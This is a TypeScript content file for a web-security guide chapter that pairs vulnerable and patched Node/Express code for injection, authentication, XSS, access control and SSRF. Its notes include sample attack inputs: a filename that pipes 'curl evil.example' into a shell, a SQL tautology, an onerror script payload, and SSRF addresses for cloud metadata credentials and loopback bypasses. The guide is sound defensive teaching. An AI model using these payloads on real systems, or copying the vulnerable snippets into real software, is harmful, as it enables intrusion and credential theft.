import { code, dont, fix, h2, note, p, rule, table, type Section } from "../types";

export const ch3: Section = {
  slug: "web-and-application-security",
  group: "chapters",
  kicker: "Chapter 3",
  title: "Web & Application Security",
  navLabel: "3. Web & Application Security",
  lede: "Five bug classes account for most of what gets found in web applications. Each has a pattern you can recognise in review.",
  plain: false,
  blocks: [
    h2("The root cause is always the same"),
    p(
      "Every bug in this chapter is one mistake wearing different clothes: the application took something the user controls and treated it as something it trusts. A string became part of a SQL statement. An ID became proof of ownership. A URL became a place the server would visit.",
    ),
    p(
      "The examples are JavaScript on Node, with Express and PostgreSQL, because that's what a lot of people ship. The patterns are identical in Python, PHP, Go and everything else. Each pair shows the vulnerable form and the patched form; the vulnerable ones are the minimum needed to recognise the smell.",
    ),

    h2("Injection"),
    p(
      "Injection happens when data is glued into a command and the interpreter can't tell where your code ends and the user's input begins.",
    ),
    fix({
      bad: `const sql =
  "SELECT id, email FROM users " +
  "WHERE email = '" + email + "'";
const { rows } = await db.query(sql);`,
      badNote:
        "Send the email as  ' OR '1'='1  and the WHERE clause is true for every row. With a UNION, the same hole reads any table the database user can see.",
      good: `const { rows } = await db.query(
  "SELECT id, email FROM users " +
    "WHERE email = $1",
  [email],
);`,
      goodNote:
        "A parameterised query sends the statement and the value separately. The value can never become SQL, whatever it contains.",
    }),
    p(
      "Parameterise every query, including the ones built by an ORM's raw-SQL escape hatch, which is where injection survives in modern codebases. Escaping by hand and blocking “dangerous” characters both fail eventually. One thing parameters can't cover is identifiers: a column name for `ORDER BY` can't be a placeholder, so check it against a fixed list of allowed names.",
    ),
    p(
      "Then limit the damage for the day you miss one. The application's database account should have the rights the application needs and no more. It has no business being able to drop tables or read another service's schema.",
    ),
    p(
      "The same bug exists wherever a string becomes a command. The shell is the other common place:",
    ),
    fix({
      bad: `const { exec } = require("node:child_process");

exec("convert " + file + " out.png");`,
      badNote:
        "A filename of  x.jpg; curl evil.example | sh  runs a second command. exec hands the whole string to a shell.",
      good: `const { execFile } =
  require("node:child_process");

execFile("convert", [file, "out.png"]);`,
      goodNote:
        "execFile runs the program directly with an argument list. No shell, so nothing interprets the semicolon.",
    }),

    h2("Authentication and sessions"),
    p(
      "Authentication fails in three places: how passwords are stored, how the session is carried, and how many guesses you allow.",
    ),
    p(
      "**Storage.** Assume your user table will leak one day. What the attacker gets should be useless. A fast hash such as SHA-256 isn't: commodity hardware tries billions of candidates a second against it. Password hashing functions are slow and salted on purpose.",
    ),
    fix({
      bad: `const crypto = require("node:crypto");

const hash = crypto
  .createHash("sha256")
  .update(password)
  .digest("hex");`,
      badNote:
        "Fast, unsalted, and identical for every user with the same password. A leaked table falls to a wordlist in hours.",
      good: `const argon2 = require("argon2");

// at sign-up
const hash = await argon2.hash(password);

// at sign-in
const ok = await argon2.verify(hash, password);`,
      goodNote:
        "Argon2id with a per-password salt stored inside the hash string. bcrypt is an acceptable second choice.",
    }),
    p(
      "**The session cookie.** After login, the server hands the browser a random session ID. Whoever holds that value is the user, so the cookie needs every protection the browser offers.",
    ),
    code(
      "Session cookie flags in Express",
      `res.cookie("sid", sessionId, {
  httpOnly: true,   // page scripts cannot read it
  secure: true,     // sent over HTTPS only
  sameSite: "lax",  // kept off most cross-site requests
  maxAge: 8 * 60 * 60 * 1000, // eight hours, in ms
});`,
    ),
    p(
      "Issue a new session ID at login, so an ID planted before authentication is worthless afterwards. Destroy the session on the server at logout; clearing the cookie alone leaves a stolen copy working. And expire sessions when the password changes.",
    ),
    p(
      "If you use JSON Web Tokens instead, two mistakes cover most of the damage. One is calling a function that decodes the token without verifying its signature. The other is letting the token choose its own algorithm.",
    ),
    fix({
      bad: `const jwt = require("jsonwebtoken");

// reads the payload, checks nothing
const user = jwt.decode(token);`,
      badNote:
        'Anyone can write a token that says  "role": "admin".  decode() will return it without complaint.',
      good: `const jwt = require("jsonwebtoken");

const user = jwt.verify(token, key, {
  algorithms: ["HS256"],
});`,
      goodNote:
        "verify() checks the signature and expiry, and the explicit list rejects tokens that claim any other algorithm.",
    }),
    p(
      "**Guessing.** A login endpoint with no limit will be hit with leaked email and password pairs from other breaches, thousands an hour. Limit attempts per account and per source address, slow down instead of locking out, and offer a second factor. With a second factor in place, a stolen password alone stops being enough, which is why it sits at the top of the list in Chapter 1.",
    ),
    p(
      "**Cross-site request forgery.** If the session lives in a cookie, the browser attaches it to requests triggered by other sites too. `SameSite=Lax` stops most of that. For anything that changes state, also require a CSRF token, and never let a GET request change anything.",
    ),

    h2("Cross-site scripting (XSS)"),
    p(
      "XSS is injection where the interpreter is the victim's browser. If user-supplied text reaches the page as markup, a script in it runs with the victim's session: it can read what they can read and click what they can click.",
    ),
    fix({
      bad: `const box = document.querySelector("#greeting");

box.innerHTML = "Hello, " + name;`,
      badNote:
        "A name of  <img src=x onerror=alert(document.domain)>  executes. innerHTML parses its input as HTML.",
      good: `const box = document.querySelector("#greeting");

box.textContent = "Hello, " + name;`,
      goodNote: "textContent inserts text. Angle brackets are shown, never parsed.",
    }),
    p(
      "It comes in three forms. **Stored**: the payload is saved, in a comment or a profile name, and runs for everyone who views it. **Reflected**: it arrives in a link and the server echoes it back into the page. **DOM-based**: page script reads it from the URL and writes it into the document without the server being involved.",
    ),
    p(
      "The defence is the same for all three: encode on output, for the context you're writing into. Template engines and frameworks such as React do this by default, which is why most modern XSS comes from the places that opt out: `innerHTML`, `dangerouslySetInnerHTML`, `v-html`, a template's “raw” filter. Search your codebase for those and justify each one. Where you must render user HTML, pass it through a sanitiser such as DOMPurify first.",
    ),
    p(
      "Then add a Content Security Policy as the second layer, so an injected script has nowhere to load from:",
    ),
    code(
      "A strict starting policy",
      `Content-Security-Policy: default-src 'self';
  script-src 'self'; object-src 'none';
  base-uri 'none'; frame-ancestors 'none'`,
    ),
    p(
      "(That's one header on one line; it's wrapped to fit.) It blocks inline scripts and scripts from other origins. `HttpOnly` cookies help too, but less than people think: the script can't read the cookie, yet it can still send requests as the user from inside their browser.",
    ),

    h2("Broken access control"),
    p(
      "This is the most common serious flaw in real applications and the one scanners are worst at finding, because the request is perfectly valid. It's just made by the wrong person.",
    ),
    fix({
      bad: `app.get("/invoices/:id", requireLogin,
  async (req, res) => {
    const { rows } = await db.query(
      "SELECT * FROM invoices WHERE id = $1",
      [req.params.id],
    );
    res.json(rows[0]);
  });`,
      badNote:
        "It checks that someone is signed in. It never checks that the invoice is theirs. Change the number in the URL and read anyone's.",
      good: `app.get("/invoices/:id", requireLogin,
  async (req, res) => {
    const { rows } = await db.query(
      "SELECT * FROM invoices " +
        "WHERE id = $1 AND owner_id = $2",
      [req.params.id, req.user.id],
    );
    if (rows.length === 0) {
      return res.sendStatus(404);
    }
    res.json(rows[0]);
  });`,
      goodNote:
        "Ownership is part of the query, taken from the session, never from the request. A miss returns 404, which doesn't confirm the record exists.",
    }),
    p(
      "The pattern has a name, insecure direct object reference, and switching to random UUIDs doesn't fix it. Unguessable IDs make it harder to stumble on; IDs leak through logs, emails and shared links all the same.",
    ),
    p(
      'Two relatives are worth checking in the same review. **Missing function-level checks**: the “Delete user” button is hidden from non-admins, but `DELETE /api/users/7` works for anyone who sends it. Hiding a control in the interface is presentation, not authorisation. **Mass assignment**: the profile endpoint copies every field from the request body into the user record, so adding `"role": "admin"` to the JSON promotes you. Accept a named list of fields and nothing else.',
    ),
    rule(
      "Deny by default. Every route should fail closed unless a check explicitly allows it, and the check belongs on the server, next to the data. Then test it the dull way: two accounts, two browser windows, and one user's IDs pasted into the other's requests.",
    ),

    h2("Server-side request forgery (SSRF)"),
    p(
      "Any feature that makes the server fetch a URL supplied by a user (import from link, webhook tester, image proxy, PDF generator) lets that user send requests from inside your network.",
    ),
    fix({
      bad: `app.get("/preview", async (req, res) => {
  const r = await fetch(req.query.url);
  res.send(await r.text());
});`,
      badNote:
        "Ask for  http://169.254.169.254/latest/meta-data/  on a cloud server and the response can include the machine's temporary credentials. Or point it at  http://localhost:6379/  and talk to services that trust the local network.",
      good: `const ALLOWED = new Set(["images.example.com"]);

app.get("/preview", async (req, res) => {
  let u;
  try {
    u = new URL(req.query.url);
  } catch {
    return res.sendStatus(400);
  }
  if (u.protocol !== "https:" ||
      !ALLOWED.has(u.hostname)) {
    return res.sendStatus(400);
  }
  const r = await fetch(u, { redirect: "error" });
  res.send(await r.text());
});`,
      goodNote:
        "Only named hosts, only HTTPS, and redirects refused, so an allowed host can't bounce the request somewhere else.",
    }),
    p(
      "Use an allowlist wherever the feature permits it. Blocklists lose: `http://2130706433/` is 127.0.0.1 written as one decimal number, `http://[::1]/` is the same machine over IPv6, and a hostname can resolve to a public address when you check it and a private one when you fetch it.",
    ),
    p(
      "If the feature must reach arbitrary sites, resolve the name yourself, reject private, loopback and link-local ranges, connect to the address you checked, and run the fetcher on a host with no route to anything internal. On AWS, require IMDSv2, which needs a token header that a simple forged GET can't supply.",
    ),

    h2("The rest of the list, briefly"),
    table(
      ["Problem", "What to do"],
      [
        [
          "Known-vulnerable dependencies",
          "Run `npm audit` or your ecosystem's equivalent in CI. Update on a schedule, not after the advisory makes the news.",
        ],
        [
          "File uploads",
          "Check type by content, rename on save, store outside the web root, serve from a separate domain.",
        ],
        [
          "Verbose errors",
          "Stack traces and SQL errors go to the log. The user gets a reference number.",
        ],
        [
          "Missing rate limits",
          "Login, password reset, sign-up and anything that sends email or costs money.",
        ],
        [
          "Secrets in the repository",
          "Scan commits before they're pushed. A leaked key is rotated, not deleted.",
        ],
        [
          "Debug endpoints left on",
          "No `/debug`, `/actuator`, `/phpinfo.php` or `.git/` reachable in production.",
        ],
      ],
    ),
    note(
      "Most of these get found by one habit: reading every request your own application makes. Put an intercepting proxy between your browser and the app (Chapter 6), click through each feature, and look at what's actually sent. The first time, you'll find a parameter you didn't know existed.",
    ),
    dont(
      "Don't rely on validation in the browser. It exists for the user's convenience. An attacker never loads your JavaScript; they send requests straight to the API with whatever values they like.",
    ),
  ],
};
